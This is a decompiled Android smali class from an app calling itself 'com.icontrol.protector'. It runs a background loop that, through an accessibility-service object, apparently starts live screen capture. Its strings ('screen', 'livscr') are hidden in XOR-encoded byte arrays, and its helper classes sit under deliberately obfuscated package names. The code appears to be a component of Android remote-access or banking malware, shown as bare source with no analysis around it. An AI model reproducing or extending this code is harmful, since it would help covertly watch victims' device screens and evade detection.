.class Lcom/icontrol/protector/WorkServices$d$b;
.super Ljava/lang/Object;
.source "SourceFile"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/icontrol/protector/WorkServices$d;->f(Landroid/content/Context;I)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic e:Landroid/content/Context;

.field final synthetic f:I


# direct methods
.method constructor <init>(Landroid/content/Context;I)V
    .locals 0

    iput-object p1, p0, Lcom/icontrol/protector/WorkServices$d$b;->e:Landroid/content/Context;

    iput p2, p0, Lcom/icontrol/protector/WorkServices$d$b;->f:I

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 7

    sget-object v0, Lcom/icontrol/protector/WorkServices;->k:Lcom/icontrol/protector/AccessServices;

    if-nez v0, :cond_0

    return-void

    :cond_0
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v0

    invoke-static {v0, v1}, Lcom/icontrol/protector/WorkServices$d;->j(J)J

    :try_start_0
    sget v0, Lcom/icontrol/protector/WorkServices;->n:I

    int-to-long v0, v0

    invoke-static {v0, v1}, Ljava/lang/Thread;->sleep(J)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    :catch_0
    const/4 v0, 0x7

    const/16 v1, 0x8

    const/4 v2, 0x0

    :try_start_1
    sget v3, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v4, 0x1e

    if-lt v3, v4, :cond_2

    iget-object v3, p0, Lcom/icontrol/protector/WorkServices$d$b;->e:Landroid/content/Context;

    sget-object v4, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ce;->X:Ljava/lang/String;

    invoke-static {v3, v4, v2}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/wy;->c(Landroid/content/Context;Ljava/lang/String;Z)Z

    move-result v3

    const/4 v4, 0x6

    if-eqz v3, :cond_1

    sget-object v3, Lcom/icontrol/protector/WorkServices;->k:Lcom/icontrol/protector/AccessServices;

    invoke-virtual {v3}, Landroid/content/Context;->getApplicationContext()Landroid/content/Context;

    move-result-object v5

    new-array v4, v4, [B

    fill-array-data v4, :array_0

    new-array v6, v1, [B

    fill-array-data v6, :array_1

    invoke-static {v4, v6}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v4

    :goto_0
    iget v6, p0, Lcom/icontrol/protector/WorkServices$d$b;->f:I

    invoke-virtual {v3, v5, v4, v6}, Lcom/icontrol/protector/AccessServices;->p(Landroid/content/Context;Ljava/lang/String;I)V

    goto :goto_1

    :cond_1
    iget-object v3, p0, Lcom/icontrol/protector/WorkServices$d$b;->e:Landroid/content/Context;

    new-array v5, v0, [B

    fill-array-data v5, :array_2

    new-array v6, v1, [B

    fill-array-data v6, :array_3

    invoke-static {v5, v6}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v5

    invoke-static {v3, v5, v2}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/wy;->c(Landroid/content/Context;Ljava/lang/String;Z)Z

    move-result v3

    if-eqz v3, :cond_2

    sget-object v3, Lcom/icontrol/protector/WorkServices;->k:Lcom/icontrol/protector/AccessServices;

    invoke-virtual {v3}, Landroid/content/Context;->getApplicationContext()Landroid/content/Context;

    move-result-object v5

    new-array v4, v4, [B

    fill-array-data v4, :array_4

    new-array v6, v1, [B

    fill-array-data v6, :array_5

    invoke-static {v4, v6}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v4
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_1

    goto :goto_0

    :catch_1
    :cond_2
    :goto_1
    iget-object v3, p0, Lcom/icontrol/protector/WorkServices$d$b;->e:Landroid/content/Context;

    sget-object v4, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ce;->X:Ljava/lang/String;

    invoke-static {v3, v4, v2}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/wy;->c(Landroid/content/Context;Ljava/lang/String;Z)Z

    move-result v3

    if-nez v3, :cond_0

    iget-object v3, p0, Lcom/icontrol/protector/WorkServices$d$b;->e:Landroid/content/Context;

    new-array v0, v0, [B

    fill-array-data v0, :array_6

    new-array v1, v1, [B

    fill-array-data v1, :array_7

    invoke-static {v0, v1}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v0

    invoke-static {v3, v0, v2}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/wy;->c(Landroid/content/Context;Ljava/lang/String;Z)Z

    move-result v0

    if-nez v0, :cond_0

    return-void

    nop

    :array_0
    .array-data 1
        0x76t
        -0x4ft
        -0x77t
        0x4bt
        0x5et
        -0x61t
    .end array-data

    nop

    :array_1
    .array-data 1
        0x5t
        -0x2et
        -0x5t
        0x2et
        0x3bt
        -0xft
        0x51t
        -0x9t
    .end array-data

    :array_2
    .array-data 1
        0x59t
        0x76t
        0x14t
        0x14t
        -0x1ct
        0x51t
        0x2at
    .end array-data

    :array_3
    .array-data 1
        0x15t
        0x1ft
        0x62t
        0x4bt
        -0x69t
        0x32t
        0x58t
        -0x60t
    .end array-data

    :array_4
    .array-data 1
        -0x53t
        -0x7bt
        0x36t
        -0x1at
        0x64t
        0x7dt
    .end array-data

    nop

    :array_5
    .array-data 1
        -0x3ft
        -0x14t
        0x40t
        -0x6bt
        0x7t
        0xft
        0x39t
        -0x29t
    .end array-data

    :array_6
    .array-data 1
        0x71t
        0x77t
        0x41t
        0x2at
        -0x7t
        -0x1bt
        0x28t
    .end array-data

    :array_7
    .array-data 1
        0x3dt
        0x1et
        0x37t
        0x75t
        -0x76t
        -0x7at
        0x5at
        -0x40t
    .end array-data
.end method
